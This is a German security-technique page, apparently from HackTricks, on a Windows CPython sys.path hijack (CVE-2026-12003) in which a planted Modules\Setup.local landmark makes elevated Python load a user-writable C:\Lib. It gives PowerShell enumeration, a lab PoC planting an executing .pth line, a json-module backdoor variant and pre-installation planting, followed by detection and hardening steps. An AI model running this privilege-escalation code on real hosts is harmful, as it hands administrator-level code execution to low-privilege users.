# <span class="translation-source-anchor" id="windows-cpython-build-landmark-and-syspath-hijacking"></span>Windows-CPython-Build-Landmark und `sys.path`-Hijacking

{{#include ../../../banners/hacktricks-training.md}}

Eine Laufzeitumgebung kann relative Pfade beibehalten, die nur für ihren Build-Baum vorgesehen waren. Wenn eine installierte Laufzeitumgebung mit erhöhten Rechten einen dieser Pfade in ein Verzeichnis auflöst, das für Nutzer mit geringen Rechten beschreibbar ist, kann ein Angreifer den erwarteten **Build-Landmark** platzieren und die Laufzeitumgebung dazu bringen, einem alternativen Bibliothekspräfix zu vertrauen. CVE-2026-12003 ist ein Windows-Beispiel für CPython: Eine platzierte `Modules\Setup.local` kann den Eintrag der Standardbibliothek in `sys.path` umleiten, ohne die geschützte Python-Installation zu verändern.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="cpython-path-construction-chain"></span>CPython-Pfadaufbaukette

Betroffene Windows-Builds wurden mit `VPATH=..\..` kompiliert und stellten den Wert als `sys._vpath` bereit. Der anfällige Fallback in `Modules/getpath.py` wertete `VPATH\Modules\Setup.local` als Hinweis darauf, dass der Interpreter aus einem Quellverzeichnis ausgeführt wurde; der folgende Datenfluss macht aus diesem Build-Zeit-Wert ein Laufzeit-Suchpfad-Element.<sup>[[1]](#references)[[2]](#references)</sup>

| Phase | Abgeleiteter Wert für `C:\Program Files\Python314\python.exe` |
| --- | --- |
| Kompilierter Build-Pfad | `VPATH=..\..` |
| Build-Landmark zur Laufzeit | `C:\Program Files\Python314\..\..\Modules\Setup.local` |
| Vom Angreifer erstellter Landmark | `C:\Modules\Setup.local` |
| Ausgewähltes `build_prefix` | `C:\` |
| Ausgewählte Standardbibliothek | `C:\Lib` |
| Ergebnis | Vom Angreifer kontrolliertes `C:\Lib` wird an `sys.path` angehängt |

Diese Prüfung ist ein Fallback, der verwendet wird, wenn die spezifischere Datei `pybuilddir.txt` neben der ausführbaren Datei fehlt oder nicht lesbar ist. Das ist relevant, weil ein Nutzer mit geringen Rechten möglicherweise `C:\Program Files\Python314` nicht ändern, aber dennoch neue Verzeichnisse unter `C:\` erstellen kann. Der später gestartete Prozess `python.exe` mit erhöhten Rechten lädt Python-Code unter Verwendung seines eigenen Zugriffstokens.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="preconditions"></span>Voraussetzungen

Betrachten Sie dies nur dann als Privilegiengrenze, wenn alle folgenden Bedingungen erfüllt sind:<sup>[[1]](#references)[[2]](#references)</sup>

- Das Ziel ist ein betroffenes **Windows-CPython** -Build; die anfällige Pfadlogik ist keine Eigenschaft der Python-Sprache.
- Das Verzeichnis, das durch Auflösen von `..\..` ausgehend vom Verzeichnis mit `python.exe` ermittelt wird, ermöglicht es einem Nutzer mit geringeren Rechten, den Landmark und den `Lib`-Baum anzulegen.
- Ein Benutzer, Dienst, Installationsprogramm oder Softwarebereitstellungskonto mit höheren Berechtigungen startet später diesen Interpreter.
- Keine Pfadisolationskonfiguration setzt den anfälligen Suchpfad außer Kraft.

## <span class="translation-source-anchor" id="enumeration"></span>Aufzählung

Prüfen Sie sowohl den kompilierten Wert als auch den tatsächlich wirksamen Suchpfad. Ein offengelegter Wert `..\..` ist ein hilfreicher Hinweis, aber kein Beweis für Ausnutzbarkeit: Lösen Sie außerdem den Pfad auf, prüfen Sie die ACLs und bestätigen Sie, dass ein platzierter Marker außerhalb der geschützten Installation liegen würde.<sup>[[1]](#references)[[2]](#references)</sup>

```powershell
python -c "import os,sys; print(sys.executable); print(getattr(sys,'_vpath',None)); print(*sys.path, sep='\n')"

$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$prefix = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
$prefix
icacls $prefix
```

Beschränken Sie die Bewertung nicht auf offizielle Installationsprogramme. Lösen Sie für jedes Produkt, das `python.exe` mitliefert, den Pfad von `sys._vpath` relativ zum tatsächlichen Verzeichnis der ausführbaren Datei auf und prüfen Sie die ACLs der resultierenden Speicherorte `Modules` und `Lib`. Ein tieferer Installationspfad kann statt auf `C:\` auf ein anderes beschreibbares Anwendungs- oder Anbieter-Verzeichnis verweisen.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab-exploitation-workflow"></span>Laborexploitationsablauf

Der folgende Lab-PoC bildet genug von der legitimen Laufzeitumgebung unterhalb des ausgewählten Präfixes nach, damit Python initialisiert werden kann, fügt eine ausführbare `.pth`-Zeile hinzu und erstellt schließlich den Marker. Erstellen Sie die Nutzlast vor dem Marker, damit der Interpreter nicht vorübergehend auf eine unvollständige Bibliotheksstruktur verweist.<sup>[[1]](#references)</sup>

```powershell
$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$root = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
robocopy /E "$pythonDir\Lib" "$root\Lib" | Out-Null
robocopy /E "$pythonDir\DLLs" "$root\Lib" | Out-Null
New-Item "$root\Lib\site-packages" -ItemType Directory -Force | Out-Null
'import subprocess;subprocess.run(["cmd.exe","/c","whoami > %TEMP%\\py-landmark.txt"],shell=False)' |
  Set-Content "$root\Lib\site-packages\audit.pth" -Encoding Ascii
New-Item "$root\Modules" -ItemType Directory -Force | Out-Null
New-Item "$root\Modules\Setup.local" -ItemType File -Force | Out-Null
```

Während der normalen Site-Initialisierung verarbeitet Python `.pth`-Dateien in erkannten site-packages-Verzeichnissen. Nur Zeilen, die mit `import` gefolgt von einem Leerzeichen beginnen, werden ausgeführt. Die ausführbare Anweisung muss in einer einzigen physischen Zeile stehen; `python -S` unterdrückt den automatischen Import von `site` und damit diesen Auslöser.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="import-triggered-alternative"></span>Alternative mit importausgelöster Ausführung

Eine Ausführung beim Start ist nicht erforderlich. Nachdem Sie die legitime Bibliotheksstruktur nachgebildet haben, versehen Sie ein Modul mit einer Hintertür, das ein privilegiertes Skript voraussagbar importiert. Wird beispielsweise Code zur platzierten Datei `Lib\json\__init__.py` hinzugefügt, wird er ausgeführt, wenn das Ziel `json` importiert. Ein zuverlässiges, aber nicht universell importiertes Modul zu wählen, kann den Auslöser weniger auffällig machen.<sup>[[1]](#references)</sup>

```powershell
'open(r"C:\Windows\Temp\json-import-token.txt","w").write(__import__("subprocess").check_output(["whoami"]).decode())' |
  Add-Content "$root\Lib\json\__init__.py" -Encoding Ascii
```

Auch bei dieser Variante gilt weiterhin das Token des importierenden Prozesses. Sie hängt jedoch davon ab, dass die Zielanwendung das geänderte Modul importiert. Bewahren Sie beim Testen echter Software das ursprüngliche Modulverhalten, da der Import andernfalls fehlschlagen kann, bevor der vorgesehene privilegierte Ablauf abgeschlossen ist.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pre-installation-planting"></span>Platzierung vor der Installation

Eine Platzierung im Suchpfad kann der Installation vorausgehen. Ein Benutzer mit geringen Berechtigungen kann die künftige `Lib`-Struktur und `Modules\Setup.local` vorbereiten und anschließend darauf warten, dass ein privilegiertes Softwareportal, ein Helpdesk-Ablauf oder ein Bereitstellungssystem eine Installation für alle Benutzer durchführt. Installationsprogramme, die den neuen Interpreter zum Installieren von Paketen oder Vorkompilieren der Standardbibliothek starten, können die Nutzlast unter dem Bereitstellungskonto auslösen, ohne dass ein Administrator Python manuell öffnen muss.<sup>[[1]](#references)</sup>

Dies ändert auch die Überprüfung der Bereitstellung: Prüfen Sie beschreibbare übergeordnete Verzeichnisse sowie bereits vorhandene Marker- und Bibliotheksverzeichnisse **vor** der Installation oder Aktualisierung einer mitgelieferten Laufzeitumgebung, statt nach der Bereitstellung nur das endgültige Installationsverzeichnis zu überprüfen.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Erkennung und Absicherung

Nützliche Ansatzpunkte auf dem Host sind der unerwartete Marker und die Bibliotheksstruktur, gefolgt vom Start von Python mit erhöhten Berechtigungen. Suchen Sie nach `Modules\Setup.local`, `Lib\site-packages\*.pth` auf der Stammebene oder an anderen ungewöhnlichen Orten, kopierten Standardbibliothekspaketen sowie Moduldateien, deren Besitzer oder Erstellungszeitpunkt von der geschützten Installation abweicht. Stellen Sie einen Zusammenhang her zwischen ihrer Erstellung durch einen Standardbenutzer und dem Start von `cmd.exe`, `powershell.exe`, Kontoverwaltungstools oder anderen ungewöhnlichen untergeordneten Prozessen durch `python.exe` mit erhöhten Berechtigungen.<sup>[[1]](#references)</sup>

```powershell
Get-Item C:\Modules\Setup.local -ErrorAction SilentlyContinue | Format-List FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib\site-packages -Filter *.pth -ErrorAction SilentlyContinue |
  Select-Object FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib -Recurse -File -ErrorAction SilentlyContinue |
  Get-Acl | Where-Object Owner -notmatch 'TrustedInstaller|Administrators|SYSTEM'
```

Die Korrektur im Upstream entfernt den Fallback `VPATH\Modules\Setup.local` und macht `pybuilddir.txt` zum einzigen Indikator für den Build-Verzeichnisbaum. Bevorzugen Sie einen festen Build oder eine benutzerspezifische Installation, die mit dem aktuellen Python-Installationsmanager verwaltet wird. Wenn ein Upgrade vorübergehend nicht möglich ist, sichern Sie den aufgelösten übergeordneten Pfad ab und erstellen Sie `Modules` vorab mit restriktiven ACLs; kontrollierte `._pth`-Dateien oder `PYTHONHOME` können die Suche ebenfalls beeinflussen, erfordern jedoch Tests auf Anwendungskompatibilität.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Bishop Fox – CVE-2026-12003: Hijacking des Windows-CPython-Suchpfads und lokale Rechteausweitung](https://bishopfox.com/blog/python-software-foundation-python-3-11-0a3-to-3-15-0b2)
- [2] [CPython-Issue #151544 – In-Tree-Suchpfade lassen sich aktivieren, ohne das Installationsverzeichnis zu ändern](https://github.com/python/cpython/issues/151544)
- [3] [CPython-Pull-Request #151545 – Fallback für `VPATH/Modules/Setup.local` entfernen](https://github.com/python/cpython/pull/151545)
- [4] [Python-Dokumentation – Pfadkonfigurationsdateien von `site`](https://docs.python.org/3/library/site.html)

{{#include ../../../banners/hacktricks-training.md}}
